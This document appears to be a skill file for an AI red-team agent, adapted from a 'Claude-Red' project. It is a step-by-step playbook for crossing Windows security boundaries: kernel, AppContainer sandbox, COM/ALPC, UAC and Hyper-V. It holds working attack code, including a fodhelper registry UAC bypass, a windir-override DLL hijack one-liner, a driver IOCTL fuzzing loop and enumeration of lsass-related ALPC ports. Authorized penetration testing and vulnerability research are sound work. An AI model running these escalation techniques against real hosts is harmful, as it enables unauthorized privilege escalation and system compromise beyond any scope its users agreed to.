---
name: offensive-windows-boundaries
description: 'Maps and attacks the Windows security-boundary taxonomy: the kernel/user
  boundary (syscall interface, win32k attack surface, driver IOCTLs), sandbox boundaries
  (AppContainer, LPAC, Chrome/Edge sandbox, Office Protected View), the hypervisor
  boundary (Hyper-V hypercalls, VBS/HVCI, Secure Kernel), COM/RPC/ALPC trust boundaries,
  and inter-session/integrity-level transitions (Medium-to-High UAC bypass, cross-session
  token manipulation). Covers attack-surface enumeration with NtObjectManager, WinObjEx64,
  RpcView, and OleViewDotNet, plus practical escalation paths through each boundary layer.
  Use when planning a privilege-escalation path on Windows, scoping a sandbox escape, or
  auditing a boundary crossing (driver, COM server, hypervisor). Activates for Windows
  boundary, kernel user, sandbox escape, AppContainer, LPAC, Hyper-V, VBS, COM boundary,
  ALPC, UAC bypass, and win32k.

  '
domain: cybersecurity
subdomain: binary-exploitation
tags:
- windows
- kernel
- sandbox-escape
- AppContainer
- Hyper-V
- COM
- ALPC
- UAC-bypass
- win32k
- ATT&CK-T1068
- ATT&CK-T1548.002
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1068
- T1548.002
- T1611
related_skills:
- offensive-windows-mitigations
- offensive-exploit-development
- offensive-container-escape
---
# Offensive: Windows Security Boundaries

## When to Use

Use this skill when you land on a Windows host and need to cross a privilege or isolation
boundary: user-to-kernel, sandbox-to-desktop, Medium-to-High integrity, VM-to-hypervisor, or
a COM/RPC/ALPC trust crossing. Each boundary defines what Microsoft considers a formal
security boundary (a bypass is an MSRC-qualifying vulnerability) vs a defense-in-depth layer
(informational, no CVE). Knowing the taxonomy determines where to invest exploit-dev time.

**Microsoft's formal security boundaries (escalation = CVE):**
- Kernel boundary (user-to-kernel via syscall/IOCTL)
- Hypervisor boundary (VM-to-host via Hyper-V)
- AppContainer (including LPAC) sandbox boundary
- Browser sandbox (Chromium GPU/renderer → broker)

**Defense-in-depth layers (bypass = informational, no patch obligation):**
- UAC (Medium → High integrity within same user session)
- Session isolation (cross-session)
- Some COM/DCOM trust crossings

**Authorization:** attack only hosts in an explicit written scope. Kernel and hypervisor
exploits will BSOD the target — confirm crash authorization.

## Prerequisites

- A Windows lab (VM) with kernel debugging enabled (`bcdedit /debug on`, WinDbg attached via
  COM/network).
- **NtObjectManager** (PowerShell: `Install-Module NtObjectManager`).
- **WinObjEx64** — kernel object namespace browser.
- **RpcView** — RPC endpoint/interface enumerator.
- **OleViewDotNet** — COM class/interface/activation enumerator.
- **Process Monitor** / **Process Hacker** — real-time boundary-crossing observation.
- For hypervisor work: a nested-virtualization-capable Hyper-V VM.

## The Boundary Gate (read first — non-negotiable)

**Crossing a boundary means your code now runs at a higher privilege or outside a sandbox. A
crash, a leak, or an enumeration inside your own boundary is NOT a crossing.** This is the
grounding discipline: enumerate the boundary, find the interface, and demonstrate code
execution or data access on the other side.

**NOT a boundary crossing:**
- A crash in a kernel driver triggered from usermode — that is a DoS/reliability bug until you
  prove controlled execution in ring 0.
- A UAC prompt bypass in the same session — Microsoft does not treat UAC as a security boundary.
  Useful for red-team ops but not a CVE-class finding.
- Enumerating RPC/COM interfaces — that is attack-surface mapping, not exploitation.

**IS a boundary crossing:**
- User-mode code achieving kernel code execution (EoP via driver IOCTL or win32k syscall).
- A sandboxed process (AppContainer/LPAC/renderer) reading or writing outside its sandbox.
- A guest VM escaping to the Hyper-V host via a hypercall or synthetic device bug.

## Workflow

### Step 1 — Enumerate the kernel attack surface
Map syscalls and driver IOCTLs reachable from your current integrity level:
```powershell
# NtObjectManager: list all accessible device objects
Import-Module NtObjectManager
$devs = Get-NtFile -Path "\Device" -DirectoryAccess Query
$devs | ForEach-Object { $_.Name }
# list drivers with their IOCTLs
Get-NtFile -Path "\Device\TargetDriver" -Access GenericRead -Share Read | Out-Null
# WinObjEx64: visually browse \Device, \Driver, \BaseNamedObjects
# win32k: enumerate USER/GDI syscalls (the historically richest kernel attack surface)
Get-NtSystemCall | Where-Object { $_.Name -like "NtUser*" -or $_.Name -like "NtGdi*" }
```
For driver IOCTL fuzzing, pair with `ioctlpus` or a custom DeviceIoControl loop.

### Step 2 — Enumerate sandbox boundaries (AppContainer / LPAC)
```powershell
# what AppContainer SID is the target process running under?
Get-NtToken -ProcessId (Get-Process msedge | Select -First 1).Id |
  Select-Object AppContainerSid, Capabilities
# enumerate accessible kernel objects from inside the sandbox
Get-NtAccessibleObject -Directory "\BaseNamedObjects" -ObjectType Mutant
# LPAC: Low Privilege AppContainer drops even more capabilities
# check if the target has WIN://SYSAPPID or WIN://PKG — these are LPAC markers
```
The attack surface from inside AppContainer is the set of kernel objects, named pipes, ALPC
ports, and COM servers reachable with the container's reduced token.

### Step 3 — Map COM / DCOM / ALPC trust crossings
```powershell
# OleViewDotNet: find COM servers that run at SYSTEM or High integrity and accept
# activation from Medium/Low/AppContainer callers
# RpcView: find RPC interfaces with interesting methods (file ops, token manipulation)
# enumerate ALPC ports accessible from your integrity level
Get-NtAlpcPort | Where-Object { $_.Name -like "*lsass*" -or $_.Name -like "*svchost*" }
```
COM abuse patterns: a Medium-integrity process instantiates a SYSTEM-level COM server that
performs a file operation on behalf of the caller (arbitrary-file-write → EoP). Look for
methods that accept file paths, registry keys, or tokens.

### Step 4 — UAC bypass (defense-in-depth, not a formal boundary)
Useful for red-team ops when you have a Medium-integrity shell and need High:
```powershell
# auto-elevating COM objects (fodhelper, computerdefaults, sdclt)
New-Item -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" `
  -Name "(Default)" -Value "cmd.exe /c whoami > C:\temp\uac.txt"
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\shell\open\command" `
  -Name "DelegateExecute" -Value ""
Start-Process "C:\Windows\System32\fodhelper.exe"
```
```cmd
:: environment-variable DLL hijack on auto-elevating binaries
:: windir override → DLL search order hijack
set "windir=C:\temp" & "C:\Windows\System32\systempropertiesadvanced.exe"
```
Verify by checking `whoami /groups` for `S-1-16-12288` (High Mandatory Level).

### Step 5 — Kernel exploitation via win32k / driver IOCTL
The win32k.sys subsystem (GDI/USER callbacks) is the most historically productive kernel
attack surface. A typical pattern:
```c
// trigger a user-mode callback from win32k that lets you free/reallocate an object
// the kernel then uses the stale pointer → UAF in ring 0
// use NtUserSetWindowLongPtr / NtUserDefSetText / menu-object patterns
// confirm EoP: TOKEN.Privileges.SeDebugPrivilege enabled, or SYSTEM shell
```
For third-party drivers: fuzz DeviceIoControl with random IOCTL codes and buffer sizes:
```python
import ctypes
from ctypes import wintypes
kernel32 = ctypes.WinDLL('kernel32')
hDev = kernel32.CreateFileW("\\\\.\\VulnDriver", 0xC0000000, 0, None, 3, 0, None)
for ioctl in range(0x222000, 0x222100, 4):
    buf = b"A" * 0x1000
    out = ctypes.create_string_buffer(0x1000)
    kernel32.DeviceIoControl(hDev, ioctl, buf, len(buf), out, 0x1000,
                             ctypes.byref(wintypes.DWORD()), None)
```

### Step 6 — Hypervisor boundary (Hyper-V escape)
The hardest boundary. Attack surface is synthetic devices (VMBus), hypercalls, and the
virtual-processor interface:
```powershell
# enumerate VMBus channels from inside the guest
Get-VMBusChannel | Select-Object ChannelId, OfferFlags, InterfaceType
# synthetic devices: virtual NIC (netvsc), virtual SCSI (storvsc), video (synthvid)
# hypercall interface: documented in the TLFS (Top-Level Functional Specification)
# fuzzing: send malformed VMBus packets or hypercall parameters from within the guest
```
A confirmed escape is code execution on the host partition. This is MSRC-critical and
extremely rare in the wild.

## Boundary Taxonomy Reference

| Boundary | Formal? | Attack surface | Classic bug class |
|----------|---------|----------------|-------------------|
| User → Kernel | Yes | Syscalls, win32k, driver IOCTLs | UAF in user-mode callbacks, IOCTL OOB write |
| AppContainer → Desktop | Yes | Reduced kernel objects, ALPC, COM | Capability leak, broker logic bug |
| LPAC → Desktop | Yes | Even fewer objects than AppContainer | Same as AC, but rarer |
| Renderer → Browser broker | Yes | Mojo IPC, GPU command buffer | Type confusion in IPC deserialization |
| Guest → Hyper-V host | Yes | VMBus, hypercalls, synthetic devices | OOB in packet parsing |
| Medium → High (UAC) | No | Auto-elevating binaries, COM objects | DLL hijack, registry redirect |
| Cross-session | No | Named objects, RPC | Session-0-to-interactive spoofing |

## Validation Gate (before reporting)

Confirm all three:

1. **What can the attacker do now?** Demonstrate the boundary was crossed: kernel code
   execution (SYSTEM shell or token steal), data read from outside the sandbox, or host-level
   access from a guest VM. A crash alone is DoS.
2. **What does the victim lose?** EoP (user → SYSTEM), sandbox escape (renderer → desktop), or
   VM escape (guest → host). State the formal vs defense-in-depth classification for accurate
   severity.
3. **Reproducible in scope?** The exploit works on the target OS build and patch level,
   reliably (or with a stated win rate for race-based bugs), and a second operator reproduces.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Security boundary** | Microsoft's formal isolation guarantee; a bypass qualifies for an MSRC CVE |
| **Defense-in-depth** | A hardening layer Microsoft does not guarantee; bypass is informational |
| **win32k** | The kernel-mode GDI/USER subsystem; historically the richest Windows kernel attack surface |
| **AppContainer** | A sandbox enforced by a restricted token with an AC SID and reduced object access |
| **LPAC** | Low Privilege AppContainer; further restricts capabilities beyond standard AppContainer |
| **ALPC** | Advanced Local Procedure Call; the kernel IPC mechanism underlying RPC and COM activation |

## Tools & Systems

- **NtObjectManager** — PowerShell module for kernel object, token, and access enumeration.
- **WinObjEx64** — visual browser for the kernel object namespace (\Device, \BaseNamedObjects).
- **RpcView** — enumerates RPC endpoints, interfaces, and methods on the local system.
- **OleViewDotNet** — COM/DCOM class and interface enumeration; finds cross-integrity activations.
- **WinDbg** — kernel debugger; essential for confirming EoP and analyzing kernel crashes.
- **Process Monitor / Process Hacker** — observe real-time boundary crossings (file, registry, network).

## Common Pitfalls

- **Treating UAC as a security boundary.** Microsoft explicitly says it is not. A UAC bypass is
  valuable for red-team ops but is not a CVE-class finding — set expectations accordingly.
- **Reporting a kernel crash as EoP.** A BSOD is a DoS bug; EoP requires controlled execution
  at ring 0 (e.g. token overwrite → SYSTEM shell).
- **Ignoring win32k.** Many researchers focus on drivers and overlook the USER/GDI callback
  surface, which has produced more kernel CVEs than any other Windows component.
- **Skipping sandbox-capability enumeration.** Without knowing what the sandbox token can
  access, you cannot map the real attack surface from inside it.
- **Assuming named-pipe access = boundary crossing.** A named pipe reachable from AppContainer
  is part of the design; the crossing is exploiting a logic bug in the pipe server.

## Related Skills & Chains

- **offensive-windows-mitigations** — after crossing a boundary, the mitigations (CFG, CET,
  HVCI) shape what exploitation primitives are available.
- **offensive-exploit-development** — weaponizes the boundary-crossing primitive (kernel UAF,
  IOCTL OOB) into reliable code execution.
- **offensive-container-escape** — the container/Docker escape analog of sandbox-escape on
  Windows; similar trust-boundary reasoning applies.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Synthesized from Microsoft's security
boundary documentation, MSRC blog posts, Project Zero win32k research, and the Hyper-V
Top-Level Functional Specification.*
